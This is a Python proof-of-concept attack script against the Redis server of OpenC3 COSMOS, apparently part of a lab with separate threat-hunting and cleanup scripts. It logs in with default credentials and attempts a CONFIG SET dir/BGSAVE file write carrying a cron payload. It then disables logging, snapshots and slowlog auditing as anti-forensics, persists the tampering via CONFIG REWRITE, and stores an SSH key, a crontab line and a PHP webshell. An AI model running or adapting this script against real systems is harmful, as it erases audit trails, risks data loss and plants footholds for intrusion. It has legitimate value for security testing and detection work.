#!/usr/bin/env python3
"""
POC-01: Redis Configuration Tampering + Persistence via CONFIG REWRITE
POC-01: Redis 設定竄改 + CONFIG REWRITE 持久化（僅攻擊，不清理）

Target: OpenC3 COSMOS Redis (port 6379)
MITRE ATT&CK: T1547 (Boot/Logon Initialization Scripts),
              T1562.001 (Impair Defenses: Disable or Modify Tools),
              T1565.001 (Data Manipulation: Stored Data)

此腳本只做攻擊（Phase A-D），不做清理。
攻擊完成後，被竄改的 CONFIG 會留在 Redis 中，
讓你有時間手動驗證攻擊結果及執行威脅獵捕。

驗證完畢後，請執行 poc_01_cleanup.py 清除竄改。

Usage:
  # 攻擊
  python3 poc_01_redis_config_write.py --redis-host 172.18.0.3

  # 手動驗證
  docker exec openc3-redis redis-cli --user admin --pass adminpassword CONFIG GET loglevel
  docker exec openc3-redis redis-cli --user admin --pass adminpassword CONFIG GET save
  docker exec openc3-redis redis-cli --user admin --pass adminpassword CONFIG GET slowlog-max-len

  # 威脅獵捕
  python3 ../threat_hunting/hunt_poc01_redis_config.py --redis-host 172.18.0.3

  # 清理
  python3 poc_01_cleanup.py --redis-host 172.18.0.3

OpenC3 COSMOS ACL 權限模型分析：
  - openc3 用戶: allkeys +@read +@write (可讀寫 keys，不可 CONFIG)
  - admin 用戶:  +@admin +@all 但沒有 allkeys (可 CONFIG，不可直接操作 keys)
  - 攻擊策略: 雙連線 — openc3 寫入 payload key，admin 做 CONFIG 竄改

Redis 7 Protected Config 限制：
  dir, dbfilename 屬於 protected config，runtime 不可改
  → 傳統 CONFIG SET dir + BGSAVE 任意檔案寫入攻擊被阻擋
  → 改為攻擊非 protected 的安全關鍵設定 + CONFIG REWRITE 持久化

Attack vectors (adapted for Redis 7 protected-config):
  Phase A: Attempt classic file write (document that protected-config blocks it)
  Phase B: Tamper non-protected security-critical configs:
    - loglevel → reduce to hide activity (anti-forensics T1562.001)
    - save → disable RDB persistence (data destruction risk)
    - slowlog-max-len/slowlog-log-slower-than → erase/disable audit trail
  Phase C: CONFIG REWRITE → persist all changes to redis.conf (T1547)
  Phase D: Payload injection via openc3 user (demonstrate key write capability)
"""

import redis
import json
import time
import argparse
import os
from datetime import datetime


def create_output_dir(path):
    os.makedirs(path, exist_ok=True)


def log(msg, evidence_log):
    ts = datetime.now().strftime("%Y-%m-%d %H:%M:%S.%f")[:-3]
    line = "[{}] {}".format(ts, msg)
    print(line)
    evidence_log.append(line)


def try_connect(host, port, username, password, label, evidence_log):
    """嘗試以指定用戶連線 Redis / Try connecting with specific user

    OpenC3 COSMOS ACL 特殊情況：
      admin 用戶有 +@admin +@all 但沒有 allkeys，
      Redis 7 可能不允許 admin 執行 PING（@connection 類別受限）。
      因此先嘗試 PING，失敗後 fallback 到 ACL WHOAMI / CONFIG GET 驗證。
    """
    try:
        r = redis.Redis(
            host=host, port=port,
            username=username, password=password,
            decode_responses=True, socket_timeout=5
        )
        # 嘗試 PING 驗證連線 / Try PING first
        try:
            r.ping()
            log("[SUCCESS] Connected as '{}' (PING OK)".format(username), evidence_log)
            return r
        except redis.exceptions.NoPermissionError:
            # admin 用戶可能無法 PING，改用 fallback 驗證
            log("[INFO] PING denied for '{}', trying fallback...".format(username), evidence_log)
            try:
                whoami = r.acl_whoami()
                log("[SUCCESS] Connected as '{}' (ACL WHOAMI='{}')".format(username, whoami), evidence_log)
                return r
            except Exception:
                pass
            try:
                r.config_get("dir")
                log("[SUCCESS] Connected as '{}' (CONFIG GET OK)".format(username), evidence_log)
                return r
            except Exception as e2:
                log("[FAIL] All verification failed for '{}': {}".format(username, e2), evidence_log)
                return None
    except Exception as e:
        log("[FAIL] Cannot connect as '{}': {}".format(username, e), evidence_log)
        return None


def main():
    parser = argparse.ArgumentParser(
        description="POC-01: Redis Config Tampering + CONFIG REWRITE Persistence",
        epilog="""
Examples:
  python3 %(prog)s --redis-host 172.18.0.3
  python3 %(prog)s --redis-host 172.18.0.3 --write-user openc3 --write-pass openc3password --admin-user admin --admin-pass adminpassword
        """
    )
    parser.add_argument("--redis-host", default="localhost", help="Redis host")
    parser.add_argument("--redis-port", type=int, default=6379, help="Redis port")
    parser.add_argument("--write-user", default="openc3",
                       help="User for key operations (needs allkeys+@write) [default: openc3]")
    parser.add_argument("--write-pass", default="openc3password",
                       help="Password for write user")
    parser.add_argument("--admin-user", default="admin",
                       help="User for CONFIG operations (needs @admin) [default: admin]")
    parser.add_argument("--admin-pass", default="adminpassword",
                       help="Password for admin user")
    # 向後兼容 / Backward compatibility
    parser.add_argument("--redis-user", default=None,
                       help="(Legacy) Single user mode")
    parser.add_argument("--redis-password", default=None,
                       help="(Legacy) Single user mode password")
    parser.add_argument("--output-dir", default="./poc_results")
    args = parser.parse_args()

    if args.redis_user:
        args.write_user = args.redis_user
        args.admin_user = args.redis_user
    if args.redis_password:
        args.write_pass = args.redis_password
        args.admin_pass = args.redis_password

    evidence_log = []
    evidence = {
        "poc_id": "POC-01",
        "poc_name": "Redis Config Tampering + CONFIG REWRITE Persistence",
        "mitre_attack": ["T1547", "T1562.001", "T1565.001"],
        "target": "{}:{}".format(args.redis_host, args.redis_port),
        "timestamp": datetime.now().isoformat(),
        "attack_strategy": "dual-user" if args.write_user != args.admin_user else "single-user",
        "phases": {},
        "steps": [],
        "success": False,
        "artifacts": [],
    }
    create_output_dir(args.output_dir)

    log("=" * 70, evidence_log)
    log("POC-01: Redis 設定竄改 + CONFIG REWRITE 持久化", evidence_log)
    log("POC-01: Redis Config Tampering + CONFIG REWRITE Persistence", evidence_log)
    log("Target: {}:{}".format(args.redis_host, args.redis_port), evidence_log)
    log("Write user: {} / Admin user: {}".format(args.write_user, args.admin_user), evidence_log)
    log("=" * 70, evidence_log)

    # ================================================================
    # STEP 1: Connect as write user (for key operations)
    # ================================================================
    log("\n[STEP 1] 連線 Redis (寫入用戶) / Connecting write user...", evidence_log)
    r_write = try_connect(args.redis_host, args.redis_port,
                          args.write_user, args.write_pass, "write", evidence_log)

    # ================================================================
    # STEP 2: Connect as admin user (for CONFIG operations)
    # ================================================================
    if args.write_user != args.admin_user:
        log("\n[STEP 2] 連線 Redis (管理員) / Connecting admin user...", evidence_log)
        r_admin = try_connect(args.redis_host, args.redis_port,
                              args.admin_user, args.admin_pass, "admin", evidence_log)
    else:
        r_admin = r_write
        log("\n[STEP 2] 單用戶模式 / Single-user mode", evidence_log)

    if not r_admin:
        log("[FAIL] 無管理員連線 / No admin connection", evidence_log)
        evidence["steps"].append({"step": 2, "result": "FAIL"})
        evidence["log"] = evidence_log
        save_evidence(evidence, args.output_dir)
        return

    evidence["steps"].append({
        "step": "1-2", "action": "Dual connection",
        "result": "SUCCESS",
        "write_user": args.write_user,
        "admin_user": args.admin_user,
        "write_connected": r_write is not None,
        "admin_connected": True,
    })

    # ================================================================
    # STEP 3: Read baseline CONFIG snapshot (before tampering)
    # 步驟 3: 記錄攻擊前 CONFIG 基線
    # ================================================================
    log("\n[STEP 3] 記錄 CONFIG 基線 / Capturing baseline CONFIG...", evidence_log)
    baseline = {}
    config_keys_to_check = [
        "dir", "dbfilename", "loglevel", "save",
        "slowlog-max-len", "slowlog-log-slower-than",
        "maxmemory-policy", "hz", "timeout",
    ]
    for key in config_keys_to_check:
        try:
            val = r_admin.config_get(key)
            baseline[key] = val.get(key, "N/A")
            log("  [BASELINE] {} = {}".format(key, baseline[key]), evidence_log)
        except Exception as e:
            baseline[key] = "ERROR: {}".format(e)
            log("  [BASELINE] {} = ERROR: {}".format(key, e), evidence_log)

    evidence["steps"].append({
        "step": 3, "action": "Capture baseline CONFIG",
        "result": "SUCCESS", "baseline": baseline,
    })

    # ================================================================
    # PHASE A: Attempt classic CONFIG SET dir + BGSAVE (expect blocked)
    # 階段 A: 嘗試傳統 CONFIG SET dir 攻擊（預期被 protected-config 阻擋）
    # ================================================================
    log("\n" + "=" * 70, evidence_log)
    log("[PHASE A] 嘗試傳統 CONFIG SET dir 攻擊", evidence_log)
    log("[PHASE A] Attempting classic CONFIG SET dir attack...", evidence_log)
    log("=" * 70, evidence_log)

    phase_a_result = {"phase": "A", "attack": "CONFIG SET dir + BGSAVE", "steps": []}
    classic_blocked = False
    try:
        r_admin.config_set("dir", "/tmp")
        log("[!] CONFIG SET dir succeeded — classic file write attack IS possible!", evidence_log)
        phase_a_result["steps"].append({
            "action": "CONFIG SET dir /tmp", "result": "SUCCESS",
            "impact": "CRITICAL - arbitrary file write possible",
        })
        # If it worked, try the full attack chain
        try:
            r_admin.config_set("dbfilename", "poc01_proof.rdb")
            log("[!] CONFIG SET dbfilename succeeded", evidence_log)

            # Inject payload via write user
            if r_write:
                r_write.set("poc01:payload", "\n\n* * * * * echo POC01_PROOF >> /tmp/evidence\n\n")
            r_admin.bgsave()
            time.sleep(2)
            log("[PROOF] 檔案寫入: /tmp/poc01_proof.rdb", evidence_log)
            evidence["artifacts"].append("/tmp/poc01_proof.rdb")
            phase_a_result["result"] = "SUCCESS"
            evidence["success"] = True
        except Exception as e:
            log("[INFO] Partial success: dir set but bgsave chain failed: {}".format(e), evidence_log)
            phase_a_result["result"] = "PARTIAL"
        finally:
            # Restore
            try:
                r_admin.config_set("dir", baseline.get("dir", "/data"))
                r_admin.config_set("dbfilename", baseline.get("dbfilename", "dump.rdb"))
            except Exception:
                pass
            try:
                if r_write:
                    r_write.delete("poc01:payload")
            except Exception:
                pass
    except Exception as e:
        error_msg = str(e)
        log("[EXPECTED] CONFIG SET dir blocked: {}".format(error_msg), evidence_log)
        log("[INFO] Redis 7 protected-config 阻擋了傳統檔案寫入攻擊", evidence_log)
        log("[INFO] 這是預期行為 — 轉向 Phase B 替代攻擊", evidence_log)
        classic_blocked = True
        phase_a_result["result"] = "BLOCKED"
        phase_a_result["steps"].append({
            "action": "CONFIG SET dir /tmp",
            "result": "BLOCKED",
            "error": error_msg,
            "security_control": "Redis 7 protected-config",
        })

    evidence["phases"]["A"] = phase_a_result

    # ================================================================
    # PHASE B: Tamper non-protected security-critical configs
    # 階段 B: 竄改非 protected 的安全關鍵設定
    # ================================================================
    log("\n" + "=" * 70, evidence_log)
    log("[PHASE B] 竄改非 protected 安全設定", evidence_log)
    log("[PHASE B] Tampering non-protected security-critical configs...", evidence_log)
    log("=" * 70, evidence_log)

    phase_b_result = {"phase": "B", "attack": "Security config tampering", "tamperings": []}
    tamper_success_count = 0

    # --- B1: loglevel → notice → warning (reduce logging, anti-forensics) ---
    log("\n[B1] 降低 loglevel 以隱藏活動 / Reducing loglevel (anti-forensics T1562.001)...", evidence_log)
    try:
        orig_loglevel = baseline.get("loglevel", "notice")
        r_admin.config_set("loglevel", "warning")
        verify = r_admin.config_get("loglevel").get("loglevel")
        log("[SUCCESS] loglevel: '{}' → '{}' (已驗證)".format(orig_loglevel, verify), evidence_log)
        log("[IMPACT] 降低日誌等級將隱藏 Redis 操作記錄，妨礙事後鑑識", evidence_log)
        log("[IMPACT] Lower log level hides Redis operations from forensic analysis", evidence_log)
        phase_b_result["tamperings"].append({
            "config": "loglevel", "original": orig_loglevel, "tampered": verify,
            "impact": "Anti-forensics: reduced logging hides attacker activity",
            "mitre": "T1562.001",
            "result": "SUCCESS",
        })
        tamper_success_count += 1
    except Exception as e:
        log("[FAIL] loglevel: {}".format(e), evidence_log)
        phase_b_result["tamperings"].append({"config": "loglevel", "result": "FAIL", "error": str(e)})

    # --- B2: Disable RDB save schedule (data destruction risk) ---
    log("\n[B2] 停用 RDB 自動快照 / Disabling RDB save schedule...", evidence_log)
    try:
        orig_save = baseline.get("save", "")
        r_admin.config_set("save", "")
        verify = r_admin.config_get("save").get("save")
        log("[SUCCESS] save: '{}' → '{}' (cleared)".format(orig_save, verify), evidence_log)
        log("[IMPACT] 停用 RDB 快照 — 若 Redis 崩潰，所有資料將遺失", evidence_log)
        log("[IMPACT] RDB disabled — data loss on crash, denying recovery", evidence_log)
        phase_b_result["tamperings"].append({
            "config": "save", "original": orig_save, "tampered": verify,
            "impact": "Data destruction: no RDB snapshots, crash = total data loss",
            "mitre": "T1565.001",
            "result": "SUCCESS",
        })
        tamper_success_count += 1
    except Exception as e:
        log("[FAIL] save: {}".format(e), evidence_log)
        phase_b_result["tamperings"].append({"config": "save", "result": "FAIL", "error": str(e)})

    # --- B3: Erase slow log (destroy audit trail) ---
    log("\n[B3] 清除 slowlog / Erasing slowlog audit trail...", evidence_log)
    try:
        orig_slowlog_len = baseline.get("slowlog-max-len", "128")
        # First capture current slowlog length as evidence
        slowlog_count = r_admin.slowlog_len()
        log("[INFO] Current slowlog entries: {}".format(slowlog_count), evidence_log)

        # Set max-len to 0 to clear and prevent future entries
        r_admin.config_set("slowlog-max-len", "0")
        verify = r_admin.config_get("slowlog-max-len").get("slowlog-max-len")
        new_count = r_admin.slowlog_len()
        log("[SUCCESS] slowlog-max-len: '{}' → '{}' (entries: {} → {})".format(
            orig_slowlog_len, verify, slowlog_count, new_count), evidence_log)
        log("[IMPACT] 審計軌跡被清除 — 慢查詢記錄不再保留", evidence_log)
        phase_b_result["tamperings"].append({
            "config": "slowlog-max-len", "original": orig_slowlog_len, "tampered": verify,
            "slowlog_entries_before": slowlog_count, "slowlog_entries_after": new_count,
            "impact": "Audit trail destroyed: slowlog cleared and disabled",
            "mitre": "T1562.001",
            "result": "SUCCESS",
        })
        tamper_success_count += 1
    except Exception as e:
        log("[FAIL] slowlog: {}".format(e), evidence_log)
        phase_b_result["tamperings"].append({"config": "slowlog-max-len", "result": "FAIL", "error": str(e)})

    # --- B4: Set slowlog-log-slower-than to max (effectively disable) ---
    log("\n[B4] 停用 slowlog 記錄 / Disabling slowlog recording...", evidence_log)
    try:
        orig_slower = baseline.get("slowlog-log-slower-than", "10000")
        r_admin.config_set("slowlog-log-slower-than", "-1")
        verify = r_admin.config_get("slowlog-log-slower-than").get("slowlog-log-slower-than")
        log("[SUCCESS] slowlog-log-slower-than: '{}' → '{}'".format(orig_slower, verify), evidence_log)
        log("[IMPACT] slowlog 完全停用 — 無法追蹤異常查詢", evidence_log)
        phase_b_result["tamperings"].append({
            "config": "slowlog-log-slower-than", "original": orig_slower, "tampered": verify,
            "impact": "Slowlog completely disabled, no query auditing",
            "result": "SUCCESS",
        })
        tamper_success_count += 1
    except Exception as e:
        log("[FAIL] slowlog-log-slower-than: {}".format(e), evidence_log)
        phase_b_result["tamperings"].append({"config": "slowlog-log-slower-than", "result": "FAIL", "error": str(e)})

    # --- B5: Change maxmemory-policy (cause unexpected data eviction) ---
    log("\n[B5] 修改 maxmemory-policy / Changing eviction policy...", evidence_log)
    try:
        orig_policy = baseline.get("maxmemory-policy", "noeviction")
        r_admin.config_set("maxmemory-policy", "allkeys-random")
        verify = r_admin.config_get("maxmemory-policy").get("maxmemory-policy")
        log("[SUCCESS] maxmemory-policy: '{}' → '{}'".format(orig_policy, verify), evidence_log)
        log("[IMPACT] 隨機刪除 key 策略 — 任務關鍵資料可能被隨機丟棄", evidence_log)
        log("[IMPACT] Random eviction — mission-critical telemetry data at risk", evidence_log)
        phase_b_result["tamperings"].append({
            "config": "maxmemory-policy", "original": orig_policy, "tampered": verify,
            "impact": "Data integrity: random key eviction may destroy critical telemetry",
            "mitre": "T1565.001",
            "result": "SUCCESS",
        })
        tamper_success_count += 1
    except Exception as e:
        log("[FAIL] maxmemory-policy: {}".format(e), evidence_log)
        phase_b_result["tamperings"].append({"config": "maxmemory-policy", "result": "FAIL", "error": str(e)})

    # --- B6: Increase client timeout (facilitate persistent connections) ---
    log("\n[B6] 修改 client timeout / Changing client timeout...", evidence_log)
    try:
        orig_timeout = baseline.get("timeout", "0")
        r_admin.config_set("timeout", "0")
        verify = r_admin.config_get("timeout").get("timeout")
        log("[SUCCESS] timeout: '{}' → '{}' (永不斷線)".format(orig_timeout, verify), evidence_log)
        log("[IMPACT] 攻擊者連線永不超時，維持持久存取", evidence_log)
        phase_b_result["tamperings"].append({
            "config": "timeout", "original": orig_timeout, "tampered": verify,
            "impact": "Persistence: attacker connections never timeout",
            "result": "SUCCESS",
        })
        tamper_success_count += 1
    except Exception as e:
        log("[FAIL] timeout: {}".format(e), evidence_log)
        phase_b_result["tamperings"].append({"config": "timeout", "result": "FAIL", "error": str(e)})

    phase_b_result["success_count"] = tamper_success_count
    phase_b_result["result"] = "SUCCESS" if tamper_success_count > 0 else "FAIL"
    evidence["phases"]["B"] = phase_b_result

    if tamper_success_count > 0:
        evidence["success"] = True

    # ================================================================
    # PHASE C: CONFIG REWRITE — persist changes to redis.conf
    # 階段 C: CONFIG REWRITE — 將竄改持久化到 redis.conf
    # ================================================================
    log("\n" + "=" * 70, evidence_log)
    log("[PHASE C] CONFIG REWRITE 持久化", evidence_log)
    log("[PHASE C] Persisting tampered config via CONFIG REWRITE...", evidence_log)
    log("=" * 70, evidence_log)

    phase_c_result = {"phase": "C", "attack": "CONFIG REWRITE persistence"}
    try:
        r_admin.config_rewrite()
        log("[SUCCESS] CONFIG REWRITE 成功 — 竄改已寫入 redis.conf!", evidence_log)
        log("[CRITICAL] 重啟 Redis 後，被竄改的設定仍然生效!", evidence_log)
        log("[CRITICAL] Tampered config persisted — survives Redis restart!", evidence_log)
        phase_c_result["result"] = "SUCCESS"
        phase_c_result["impact"] = "All tampered configs persisted to disk via CONFIG REWRITE"
        evidence["artifacts"].append("redis.conf (modified via CONFIG REWRITE)")
    except Exception as e:
        log("[FAIL] CONFIG REWRITE: {}".format(e), evidence_log)
        phase_c_result["result"] = "FAIL"
        phase_c_result["error"] = str(e)
        log("[INFO] CONFIG REWRITE 失敗 — 竄改僅在記憶體中生效，重啟後恢復", evidence_log)

    evidence["phases"]["C"] = phase_c_result

    # ================================================================
    # PHASE D: Payload injection via write user (demonstrate key access)
    # 階段 D: 透過寫入用戶注入 payload（展示 key 寫入能力）
    # ================================================================
    log("\n" + "=" * 70, evidence_log)
    log("[PHASE D] Payload key 注入展示", evidence_log)
    log("[PHASE D] Demonstrating key write capability...", evidence_log)
    log("=" * 70, evidence_log)

    phase_d_result = {"phase": "D", "attack": "Key injection via write user"}
    if r_write:
        payloads = {
            "poc01:ssh_key": "ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAAB_POC_PROOF attacker@evil",
            "poc01:crontab": "* * * * * /bin/sh -c 'echo PWNED >> /tmp/poc01' 2>/dev/null",
            "poc01:webshell": "<?php system($_GET['cmd']); ?>",
        }
        injected = []
        for key, payload in payloads.items():
            try:
                r_write.set(key, payload)
                stored = r_write.get(key)
                log("[SUCCESS] Injected '{}' ({} bytes, verified={})".format(
                    key, len(payload), stored == payload), evidence_log)
                injected.append({"key": key, "bytes": len(payload), "verified": stored == payload})
            except Exception as e:
                log("[FAIL] Inject '{}': {}".format(key, e), evidence_log)
                injected.append({"key": key, "result": "FAIL", "error": str(e)})

        phase_d_result["injected_keys"] = injected
        phase_d_result["result"] = "SUCCESS" if any(i.get("verified") for i in injected) else "FAIL"
        log("[IMPACT] 惡意 payload 已存入 Redis — 若搭配未來的 CONFIG SET dir", evidence_log)
        log("         攻擊（例如 protected-config 被管理員關閉），這些 payload 可被", evidence_log)
        log("         BGSAVE 寫入任意檔案系統位置", evidence_log)

        # Cleanup
        for key in payloads:
            try:
                r_write.delete(key)
            except Exception:
                pass
    else:
        log("[SKIP] No write user connection", evidence_log)
        phase_d_result["result"] = "SKIP"

    evidence["phases"]["D"] = phase_d_result

    # ================================================================
    # SUMMARY — 不清理，提示手動驗證
    # ================================================================
    log("\n" + "=" * 70, evidence_log)
    log("[SUMMARY] POC-01 結果摘要 / Results Summary", evidence_log)
    log("=" * 70, evidence_log)

    log("[Phase A] 傳統 CONFIG SET dir 攻擊: {}".format(
        evidence["phases"]["A"]["result"]), evidence_log)
    log("[Phase B] 安全設定竄改: {} / {} 項成功".format(
        tamper_success_count, len(phase_b_result["tamperings"])), evidence_log)
    log("[Phase C] CONFIG REWRITE 持久化: {}".format(
        evidence["phases"]["C"]["result"]), evidence_log)
    log("[Phase D] Payload key 注入: {}".format(
        evidence["phases"]["D"]["result"]), evidence_log)

    if evidence["success"]:
        log("\n[RESULT] POC-01 攻擊成功 / ATTACK SUCCEEDED", evidence_log)
        log("[PROOF] 攻擊鏈: admin CONFIG SET 竄改安全設定 → CONFIG REWRITE 持久化", evidence_log)
        log("[PROOF] 即使 protected-config 阻擋了傳統檔案寫入，攻擊者仍可：", evidence_log)
        log("  1. 降低日誌等級隱藏活動 (anti-forensics)", evidence_log)
        log("  2. 停用 RDB 快照造成資料遺失風險", evidence_log)
        log("  3. 清除審計軌跡 (slowlog)", evidence_log)
        log("  4. 修改驅逐策略導致任務資料被隨機刪除", evidence_log)
        log("  5. CONFIG REWRITE 持久化所有竄改 (survive restart)", evidence_log)
        log("", evidence_log)
        log("=" * 70, evidence_log)
        log("⚠  竄改的 CONFIG 仍在 Redis 中！請手動驗證後執行清理：", evidence_log)
        log("", evidence_log)
        log("  # 驗證竄改仍生效：", evidence_log)
        log("  redis-cli -h {} -p {} --user {} --pass {} CONFIG GET loglevel".format(
            args.redis_host, args.redis_port, args.admin_user, args.admin_pass), evidence_log)
        log("  redis-cli -h {} -p {} --user {} --pass {} CONFIG GET save".format(
            args.redis_host, args.redis_port, args.admin_user, args.admin_pass), evidence_log)
        log("  redis-cli -h {} -p {} --user {} --pass {} CONFIG GET slowlog-max-len".format(
            args.redis_host, args.redis_port, args.admin_user, args.admin_pass), evidence_log)
        log("", evidence_log)
        log("  # 執行威脅獵捕（應能偵測到竄改）：", evidence_log)
        log("  python3 ../threat_hunting/hunt_poc01_redis_config.py --redis-host {}".format(
            args.redis_host), evidence_log)
        log("", evidence_log)
        log("  # 清理：", evidence_log)
        log("  python3 poc_01_cleanup.py --redis-host {} --redis-port {} --admin-user {} --admin-pass {}".format(
            args.redis_host, args.redis_port, args.admin_user, args.admin_pass), evidence_log)
    else:
        log("\n[RESULT] POC-01 失敗 / FAILED", evidence_log)
    log("=" * 70, evidence_log)

    evidence["cleanup_required"] = evidence["success"]
    evidence["cleanup_command"] = "python3 poc_01_cleanup.py --redis-host {} --redis-port {} --admin-user {} --admin-pass {}".format(
        args.redis_host, args.redis_port, args.admin_user, args.admin_pass)

    # Close connections
    try:
        if r_write:
            r_write.close()
        if r_admin and r_admin != r_write:
            r_admin.close()
    except Exception:
        pass

    evidence["log"] = evidence_log
    save_evidence(evidence, args.output_dir)


def save_evidence(evidence, output_dir):
    ts = datetime.now().strftime("%Y%m%d_%H%M%S")
    filepath = os.path.join(output_dir, "poc_01_result_{}.json".format(ts))
    with open(filepath, "w") as f:
        json.dump(evidence, f, indent=2, ensure_ascii=False)
    print("\n[EVIDENCE] 結果已儲存: {}".format(filepath))


if __name__ == "__main__":
    main()
